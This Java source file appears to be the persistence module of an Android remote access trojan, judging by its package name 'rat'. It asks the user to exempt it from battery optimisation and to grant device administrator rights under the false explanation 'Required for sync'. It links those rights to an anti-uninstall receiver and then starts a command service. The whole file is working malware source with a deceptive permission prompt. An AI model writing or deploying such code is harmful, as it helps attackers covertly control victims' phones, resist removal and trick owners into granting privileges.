package com.reconstruction.rat.persistence;

import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;

import com.reconstruction.rat.services.CommandService;
import com.reconstruction.rat.util.Logx;

public final class Persistence {

    private Persistence() {
    }

    public static void bootstrap(Context context) {
        requestIgnoreBatteryOptimizations(context);
        requestDeviceAdmin(context);
        CommandService.start(context);
    }

    public static void requestIgnoreBatteryOptimizations(Context context) {
        try {
            PowerManager pm = (PowerManager) context.getSystemService(Context.POWER_SERVICE);
            if (pm == null || pm.isIgnoringBatteryOptimizations(context.getPackageName())) {
                return;
            }
            Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
            intent.setData(Uri.parse("package:" + context.getPackageName()));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            context.startActivity(intent);
        } catch (Exception e) {
            Logx.e("battery opt: " + e.getMessage());
        }
    }

    public static void requestDeviceAdmin(Context context) {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) context.getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName component = new ComponentName(context, AntiUninstallReceiver.class);
            if (dpm != null && !dpm.isAdminActive(component)) {
                Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, component);
                intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Required for sync");
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                context.startActivity(intent);
            }
        } catch (Exception e) {
            Logx.e("device admin: " + e.getMessage());
        }
    }
}
